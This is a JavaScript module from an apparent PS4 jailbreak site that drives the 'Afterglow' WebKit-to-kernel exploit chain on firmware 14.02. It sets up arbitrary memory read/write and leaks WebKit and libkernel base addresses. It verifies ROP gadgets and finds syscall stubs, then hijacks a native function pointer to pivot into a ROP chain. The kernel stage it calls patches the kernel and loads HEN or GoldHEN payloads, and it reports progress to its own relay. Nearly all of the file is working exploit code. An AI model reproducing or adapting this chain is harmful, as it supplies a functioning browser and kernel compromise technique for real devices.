/*
    Grondines Afterglow adapter for PS4 firmware 14.02.

    The WebKit primitive setup below is adapted from afterglow/jb.js in
    odiecay/pwn (raw13g host, MIT licence; see afterglow/LICENSE-raw13g).
    The kernel stage and payload loaders are afterglow/afterglow.js from
    well0nez/afterglow-web (AGPL-3.0-or-later; see afterglow/LICENSE),
    carrying local changes for NexHEN direct-entry payloads and module-relative
    patch-set loading.

    This module does not run on page load. The Grondines UI calls
    runGrondinesAfterglow(mode) only after the user presses one of the three
    mode buttons for firmware 14.02. Logs and progress are sent to the
    permanent Cloudflare relay for the current page session.
*/

import { establishPrimitive } from "./afterglow/core.js";
import { installWindowP, pairStatus } from "./afterglow/mem.js";
import { int64 } from "./afterglow/int64.js";
import { PS4, offsetsFor } from "./afterglow/ps4_offsets.js";
import * as ag from "./afterglow/afterglow.js";

const FW_KEY = "14.02";
const AFTERGLOW_TOTAL = 5;
const ATTEMPTS = 8;

const SYS = {
  getpid: 20,
  getuid: 0x18,
  close: 6,
  socket: 97,
  socketpair: 0x87,
  getsockopt: 118,
  setsockopt: 0x69,
  mmap: 477,
  munmap: 73,
  thr_self: 432,
  getgroups: 79,
  getgid: 47,
  cpuset_getaffinity: 487,
  cpuset_setaffinity: 488,
  aio_multi_poll: 664,
  aio_multi_delete: 662,
  getegid: 43,
  aio_multi_wait: 663,
  aio_multi_cancel: 666,
  aio_submit_cmd: 669,
  write: 4,
  sysctl: 202,
  kill: 37,
  getppid: 39,
};

const JSVALUE_UNDEFINED = new int64(0x0a, 0xfffffff7);
const keepAlive = [];
let mainMf = null,
  mainOrig = null,
  mainArmed = false;

let running = false;
let lastProgressStep = 0;
let lastProgressPhase = "";

/* --------------------------------------------------------------- relay I/O */

function apiUrl(path) {
  return window.__GRONDINES_API_URL
    ? window.__GRONDINES_API_URL(path)
    : path;
}

function bounded(promise, ms) {
  let timer = null;
  const wait = new Promise(function (resolve) {
    timer = setTimeout(resolve, ms);
  });
  return Promise.race([Promise.resolve(promise).catch(function () {}), wait])
    .then(function (value) {
      if (timer !== null) clearTimeout(timer);
      return value;
    }, function () {
      if (timer !== null) clearTimeout(timer);
    });
}

const logQueue = [];
let logTimer = null;
let flushPromise = null;

function flushLogs() {
  if (logTimer !== null) {
    clearTimeout(logTimer);
    logTimer = null;
  }
  if (flushPromise) return flushPromise;
  flushPromise = (async function () {
    try {
      while (logQueue.length) {
        const batch = logQueue.splice(0, 100);
        try {
          await fetch(apiUrl("/logbatch"), {
            method: "POST",
            headers: { "Content-Type": "text/plain;charset=utf-8" },
            body: JSON.stringify({ items: batch }),
          });
        } catch (e) { /* relay unavailable; exploit result is unchanged */ }
      }
    } finally {
      flushPromise = null;
      if (logQueue.length) flushLogs();
    }
  })();
  return flushPromise;
}

function queueBatchLog(tag, detail) {
  logQueue.push({
    tag: String(tag == null ? "" : tag).slice(0, 24),
    detail: String(detail == null ? "" : detail).slice(0, 1200),
  });
  if (logQueue.length >= 80) {
    flushLogs();
    return;
  }
  if (logTimer === null) {
    logTimer = setTimeout(function () {
      logTimer = null;
      flushLogs();
    }, 300);
  }
}

function postProgress(payload) {
  const url = apiUrl("/jbprogress");
  let request;
  try {
    request = fetch(url, {
      method: "POST",
      headers: { "Content-Type": "text/plain;charset=utf-8" },
      body: JSON.stringify(payload),
    }).catch(function () {});
  } catch (e) {
    request = Promise.resolve();
  }
  /* A launching payload can restart SceShellUI before a normal fetch
     settles. Beacons are handed to the network process, so a terminal state
     also gets a second chance to reach the relay. Duplicates are harmless:
     the relay ignores progress once a run is done or failed. */
  if (payload && (payload.state === "done" || payload.state === "failed")) {
    try {
      if (navigator.sendBeacon && typeof Blob === "function") {
        const blob = new Blob([JSON.stringify(payload)], {
          type: "text/plain;charset=utf-8",
        });
        navigator.sendBeacon(url, blob);
      }
    } catch (e) {}
  }
  return request;
}

function report(step, phase) {
  step = Math.max(1, Math.min(AFTERGLOW_TOTAL, step | 0));
  phase = String(phase || "").slice(0, 140);
  if (step < lastProgressStep) return;
  if (step === lastProgressStep && phase === lastProgressPhase) return;
  lastProgressStep = step;
  lastProgressPhase = phase;
  postProgress({ state: "running", step: step, phase: phase });
}

function notifyOutcome(ok, detail) {
  try {
    if (typeof window.__grondinesClientOutcome === "function")
      window.__grondinesClientOutcome(!!ok, String(detail || ""));
  } catch (e) {}
}

function noteAfterglowLine(d) {
  if (d.indexOf("[9] jailbroken") >= 0) {
    report(3, "racine · uid 0");
  } else if (d.indexOf("[10] kernel interface") >= 0) {
    report(3, "handles défusés");
  } else if (d.indexOf("[6] kernel patched") >= 0 ||
             d.indexOf("[8] ") >= 0 ||
             d.indexOf("[7] gate is live") >= 0) {
    report(3, "noyau patché");
  } else if (d.indexOf("[g] [") >= 0 ||
             d.indexOf("[g] ") >= 0 ||
             d.indexOf("[p] ") >= 0 ||
             d.indexOf("[e] ") >= 0) {
    report(4, "chargement payload");
  } else if (d.indexOf("[1]") >= 0) {
    report(2, "noyau · fuite");
  }
}

function mark(tag, detail) {
  const t = String(tag == null ? "" : tag);
  let d = detail == null ? "" : String(detail);
  d = d.replace(/\s+/g, " ").trim();
  if (d.length > 1200) d = d.slice(0, 1200) + "...";
  if (t === "AG") noteAfterglowLine(d);
  queueBatchLog(t, d);
}

function trace(tag, detail) {
  let verbose = false;
  try {
    verbose = new URLSearchParams(location.search).get("verbose") === "1";
  } catch (e) {}
  if (verbose) mark(tag, detail);
}

function state() {}

function check(name, ok, detail) {
  mark(ok ? "PROOF-OK" : "PROOF-FAIL", name + (detail ? "  " + detail : ""));
  if (!ok) throw new Error(name + (detail ? ": " + detail : ""));
  return true;
}

/* ------------------------------------------------------------ kernel chain */

export async function runGrondinesAfterglow(mode) {
  if (running) return false;
  mode = String(mode || "");
  if (mode !== "ps4hen" && mode !== "goldhen" && mode !== "nexhen") {
    mark("GRONDINES-FAIL", "unknown mode " + mode);
    notifyOutcome(false, "mode inconnu: " + mode);
    return false;
  }
  running = true;
  lastProgressStep = 0;
  lastProgressPhase = "";

  const label = mode === "goldhen"
    ? "goldhen.bin"
    : mode === "nexhen"
      ? "nexHEN-PS4.bin"
      : "hen.bin";
  const payloadUrl = mode === "goldhen"
    ? new URL("afterglow/goldhen.bin", document.baseURI).href
    : mode === "nexhen"
      ? new URL("payloads/nexHEN-PS4.bin", document.baseURI).href
      : new URL("afterglow/hen.bin", document.baseURI).href;

  try {
    const detected = offsetsFor(navigator.userAgent || "").key;
    mark("GRONDINES-UA", navigator.userAgent || "(empty)");
    mark("GRONDINES-FW", "selector=14.02 detected=" + (detected || "unknown"));
    if (!detected) {
      throw new Error("navigateur non-PS4 détecté — aucune exploitation lancée");
    }
    if (detected !== FW_KEY) {
      throw new Error("la console annonce le firmware " + detected
        + " mais le sélecteur est sur 14.02 — aucune exploitation lancée");
    }
    const off = PS4[FW_KEY];
    if (!off) throw new Error("offsets PS4 absents pour " + FW_KEY);
    mark("GRONDINES-START", "mode=" + mode + " payload=" + payloadUrl);
    mark("FW-STATUS", off.fw_status || "none");
    mark("FW-KTABLE", "kernel=afterglow.js fw=" + FW_KEY + " payload=" + label);

    report(1, "primitive WebKit");
    await new Promise(function (resolve) { setTimeout(resolve, 0); });

    const PRIMITIVE_LOUD = /FAIL|ERROR|THREW|RETRY|ABORT|PASS/i;
    const carrier = await establishPrimitive({
      maxAttempts: ATTEMPTS,
      onEvent: function (tag, detail, attempt) {
        const writer = PRIMITIVE_LOUD.test(tag) ? mark : trace;
        writer(
          tag,
          (attempt != null ? "[" + attempt + "] " : "") + (detail || ""),
        );
      },
    });
    installWindowP(carrier, { promote: false });
    if (!window.p) throw new Error("window.p was not installed");
    let p = window.p;
    mark(
      "PAIR-STATUS",
      "state=" + pairStatus.state + " promoted=" + pairStatus.promoted,
    );
    mark("PRIMITIVE-OK", "");

    const cell = p.leakval(Math.expm1);
    const nativeFn = p.read8(
      p.read8(cell.add32(0x18)).add32(off.wk_JSFunction_m_function),
    );
    const webkitBase = nativeFn.sub32(off.wk_expm1_builtin);
    const errorFn = p.read8(webkitBase.add32(off.wk___imp___error));
    let libkernelBase = errorFn.sub32(off.k__error);

    /* Own kernel stage: align libkernel exactly as jb.js does for Afterglow. */
    const libkernelAdjust = libkernelBase.low & 0x3fff;
    if (libkernelAdjust !== 0) {
      libkernelBase = libkernelBase.sub32(libkernelAdjust);
      mark(
        "HX1400-LIBKERNEL-ALIGN",
        "adjust=0x" + libkernelAdjust.toString(16) + " base=" + libkernelBase,
      );
    }

    mark("BASES", "webkit=" + webkitBase + " libkernel=" + libkernelBase);
    const aligned = (v) => v.hi > 0 && (v.low & 0x3fff) === 0;
    check(
      "module-bases-0x4000-aligned",
      aligned(webkitBase) && aligned(libkernelBase),
      "",
    );

    const G = {};
    const GAD = [
      ["POP_RDI_RET", off.wk_POP_RDI_RET, [0x5f, 0xc3]],
      ["POP_RSI_RET", off.wk_POP_RSI_RET, [0x5e, 0xc3]],
      ["POP_RDX_RET", off.wk_POP_RDX_RET, [0x5a, 0xc3]],
      ["POP_RCX_RET", off.wk_POP_RCX_RET, [0x59, 0xc3]],
      ["POP_R8_RET", off.wk_POP_R8_RET, [null, 0x58, 0xc3]],
      ["POP_R9_RET", off.wk_POP_R9_RET, [null, 0x59, 0xc3]],
      ["POP_RAX_RET", off.wk_POP_RAX_RET, [0x58, 0xc3]],
      ["LEAVE_RET", off.wk_LEAVE_RET, [0xc9, 0xc3]],
      [
        "MOV_RDI_RAX_RET",
        off.wk_MOV_QWORD_PTR_RDI_RAX_RET,
        [0x48, 0x89, 0x07, 0xc3],
      ],
      ["G0", off.wk_MOV_RDI_RSI_30_CALL, [0x48, 0x8b, 0x7e, 0x30]],
      ["G1", off.wk_POP_RAX_MOV_RAX_JMP_18, [0x58, 0x48, 0x8b, 0x07]],
      ["G2", off.wk_PUSH_RBP_MOV_RBP_RSP_10, [0x55, 0x48, 0x89, 0xe5]],
      ["G3", off.wk_MOV_RDI_RAX_8_CALL_20, [0x48, 0x8b, 0x78, 0x08]],
      [
        "G4",
        off.wk_MOV_RDX_RAX_18_CALL_10,
        [0x48, 0x8b, 0x50, off.pivot_view_sp],
      ],
      ["G5", off.wk_PUSH_RDX_POP_RSP_RET, [0x52, 0x5c, 0xc3]],
    ];
    let gated = 0;
    for (const [nm, rva, pat] of GAD) {
      const a = webkitBase.add32(rva);
      let good = true;
      for (let i = 0; i < pat.length; ++i) {
        if (pat[i] === null) continue;
        if (p.read1(a.add32(i)) !== pat[i]) {
          good = false;
          break;
        }
      }
      if (good) {
        G[nm] = a;
        gated++;
      } else mark("GADGET-BAD", nm);
    }
    check(
      "gadget-table-fits-module",
      gated === GAD.length,
      gated + "/" + GAD.length,
    );
    const argGadget = [
      G.POP_RDI_RET,
      G.POP_RSI_RET,
      G.POP_RDX_RET,
      G.POP_RCX_RET,
      G.POP_R8_RET,
      G.POP_R9_RET,
    ];

    const stubAddr = new Map();
    let seeded = 0;
    if (off.k_stubs) {
      for (const numStr in off.k_stubs) {
        const num = +numStr,
          o = off.k_stubs[numStr];
        const v = p.read8(libkernelBase.add32(o));
        if ((v.low & 0x00ffffff) !== 0xc0c748 || v.hi >>> 24 !== 0x49) continue;
        if (((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0 !== num)
          continue;
        stubAddr.set(num, libkernelBase.add32(o));
        seeded++;
      }
    }
    const need = new Set(
      Object.keys(SYS)
        .map((k) => SYS[k])
        .filter((n) => !stubAddr.has(n)),
    );
    let scanned = 0;
    for (let o = 0; o < off.k_scan_stage1 && need.size; o += 16) {
      const v = p.read8(libkernelBase.add32(o));
      if ((v.low & 0x00ffffff) !== 0xc0c748 || v.hi >>> 24 !== 0x49) continue;
      const num = ((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0;
      if (!need.has(num)) continue;
      stubAddr.set(num, libkernelBase.add32(o));
      need.delete(num);
      scanned++;
    }
    mark("STUBS", "seeded=" + seeded + " scanned=" + scanned);
    const miss = Object.keys(SYS).filter((k) => !stubAddr.has(SYS[k]));
    check("syscall-page-needs-stub", miss.length === 0, miss.join(","));

    function bufAddr(ab) {
      const c = p.leakval(ab);
      return p.read8(
        p
          .read8(c.add32(off.wk_ArrayBuffer_m_impl))
          .add32(off.wk_ArrayBuffer_m_contents_m_data),
      );
    }
    function put(dv, at, v) {
      if (typeof v === "number") {
        dv.setUint32(at, v >>> 0, true);
        dv.setUint32(at + 4, v < 0 ? 0xffffffff : 0, true);
      } else {
        dv.setUint32(at, v.low >>> 0, true);
        dv.setUint32(at + 4, v.hi >>> 0, true);
      }
    }
    const PB_SIZE = Math.max(0x28, (off.pivot_view_sp + 8 + 0xf) & ~0xf);
    function makeCtx() {
      const sb = new ArrayBuffer(0x20),
        pb = new ArrayBuffer(PB_SIZE);
      const kb = new ArrayBuffer(0x2000),
        fb = new ArrayBuffer(0x40);
      keepAlive.push(sb, pb, kb, fb);
      const c = {
        storeDv: new DataView(sb),
        pivotDv: new DataView(pb),
        stackDv: new DataView(kb),
        frameDv: new DataView(fb),
        stackU8: new Uint8Array(kb),
        frameU8: new Uint8Array(fb),
      };
      keepAlive.push(
        c.storeDv,
        c.pivotDv,
        c.stackDv,
        c.frameDv,
        c.stackU8,
        c.frameU8,
      );
      c.S = bufAddr(sb);
      c.P = bufAddr(pb);
      c.K = bufAddr(kb);
      c.F = bufAddr(fb);
      put(c.storeDv, 0x00, G.G1);
      put(c.storeDv, 0x08, c.P);
      put(c.storeDv, 0x10, G.G3);
      put(c.storeDv, 0x18, G.G2);
      put(c.pivotDv, 0x00, c.P);
      put(c.pivotDv, 0x10, G.G5);
      put(c.pivotDv, 0x20, G.G4);
      return c;
    }
    function layout(c, target, args) {
      c.stackU8.fill(0);
      c.frameU8.fill(0);
      const insts = [];
      for (let i = 0; i < args.length; ++i) {
        insts.push(argGadget[i]);
        insts.push(args[i]);
      }
      const targetIdx = insts.length;
      insts.push(target);
      insts.push(G.POP_RDI_RET);
      insts.push(c.F);
      insts.push(G.MOV_RDI_RAX_RET);
      insts.push(G.POP_RAX_RET);
      insts.push(JSVALUE_UNDEFINED);
      insts.push(G.LEAVE_RET);
      let at = 0x2000 - 8 * insts.length;
      if (((c.K.low + at + 8 * targetIdx) & 0xf) !== 0) at -= 8;
      for (let i = 0; i < insts.length; ++i)
        put(c.stackDv, at + 8 * i, insts[i]);
      put(c.pivotDv, off.pivot_view_sp, c.K.add32(at));
    }
    const M = makeCtx();
    mainMf = p.read8(cell.add32(0x18)).add32(off.wk_JSFunction_m_function);
    mainOrig = p.read8(mainMf);
    const pivotObj = {};
    keepAlive.push(pivotObj);
    const pivotCell = p.leakval(pivotObj);
    p.write8(mainMf, G.G0);
    mainArmed = true;
    function callAddr(target, args) {
      layout(M, target, args);
      const saved = p.read8(pivotCell);
      p.write8(pivotCell, M.S);
      Math.expm1(pivotObj);
      p.write8(pivotCell, saved);
      return {
        lo: M.frameDv.getUint32(0, true),
        hi: M.frameDv.getUint32(4, true),
        i32: M.frameDv.getUint32(0, true) | 0,
      };
    }
    function prepareMany(calls) {
      const c = M, RET = G.POP_RDI_RET.add32(1);
      const insts = [];
      for (let k = 0; k < calls.length; ++k) {
        const args = calls[k][1];
        for (let i = 0; i < args.length; ++i) {
          insts.push(argGadget[i]);
          insts.push(args[i]);
        }
        insts.push(calls[k][0]);
        if ((args.length * 2 + 1) % 2 === 1) insts.push(RET);
      }
      insts.push(G.POP_RDI_RET);
      insts.push(c.F);
      insts.push(G.MOV_RDI_RAX_RET);
      insts.push(G.POP_RAX_RET);
      insts.push(JSVALUE_UNDEFINED);
      insts.push(G.LEAVE_RET);
      let at = 0x2000 - 8 * insts.length;
      if (at < 0x40) throw new Error("prepareMany: " + calls.length + " does not fit");
      if (((c.K.low + at) & 0xf) !== 0) at -= 8;
      const bytes = new Uint8Array(8 * insts.length);
      const bdv = new DataView(bytes.buffer);
      for (let i = 0; i < insts.length; ++i) put(bdv, 8 * i, insts[i]);
      keepAlive.push(bytes, bdv);
      return { bytes: bytes, at: at, sp: c.K.add32(at) };
    }
    function runPrepared(prep) {
      const c = M;
      c.frameU8.fill(0);
      c.stackU8.set(prep.bytes, prep.at);
      put(c.pivotDv, off.pivot_view_sp, prep.sp);
      const saved = p.read8(pivotCell);
      p.write8(pivotCell, M.S);
      Math.expm1(pivotObj);
      p.write8(pivotCell, saved);
      return {
        lo: M.frameDv.getUint32(0, true),
        hi: M.frameDv.getUint32(4, true),
        i32: M.frameDv.getUint32(0, true) | 0,
      };
    }
    const sc = (num, ...a) => callAddr(stubAddr.get(num), a);
    function errno() {
      const r = callAddr(errorFn, []);
      const a = new int64(r.lo, r.hi);
      return a.hi === 0 && a.low === 0 ? -1 : p.read4(a) | 0;
    }

    report(2, "noyau Afterglow");
    await new Promise(function (resolve) { setTimeout(resolve, 0); });

    const agParams = new URLSearchParams();
    agParams.set("payload", payloadUrl);
    agParams.set("mode", mode);
    if (mode === "nexhen") agParams.set("direct", "1");

    const agCtx = {
      p: p,
      callAddr: callAddr,
      bufAddr: bufAddr,
      errno: errno,
      params: agParams,
      keepAlive: keepAlive,
      mark: mark,
      state: state,
      libkernelBase: libkernelBase,
      webkitBase: webkitBase,
      stubAddr: stubAddr,
      off: off,
      fw: FW_KEY,
      prepareMany: prepareMany,
      runPrepared: runPrepared,
    };

    const iface = await ag.runAfterglow(agCtx, { tries: 4 });
    if (!iface) throw new Error("Afterglow n'a pas retourné d'interface noyau");
    if (iface.payload !== true) {
      throw new Error("le noyau est ouvert mais le payload " + label
        + " n'a pas démarré");
    }

    mark("GRONDINES-PAYLOAD", mode + " started=true payload=" + label);
    const logFlush = flushLogs();
    const doneRequest = postProgress({
      state: "done",
      step: AFTERGLOW_TOTAL,
      phase: label + " lancé",
    });
    notifyOutcome(true, label + " lancé");
    await bounded(logFlush, 1500);
    await bounded(doneRequest, 2500);
    return true;
  } catch (err) {
    const message = err && err.message ? err.message : String(err);
    try { mark("GRONDINES-FAIL", message); } catch (e) {}
    const logFlush = flushLogs();
    const failRequest = postProgress({
      state: "failed",
      phase: "échec",
      err: message,
    });
    notifyOutcome(false, message);
    await bounded(logFlush, 1500);
    await bounded(failRequest, 2500);
    return false;
  } finally {
    running = false;
  }
}

if (typeof window !== "undefined") {
  window.__grondinesRunAfterglow = runGrondinesAfterglow;
  window.__grondinesAfterglowReady = true;
  try {
    window.dispatchEvent(new Event("grondines-afterglow-ready"));
  } catch (e) {}
}
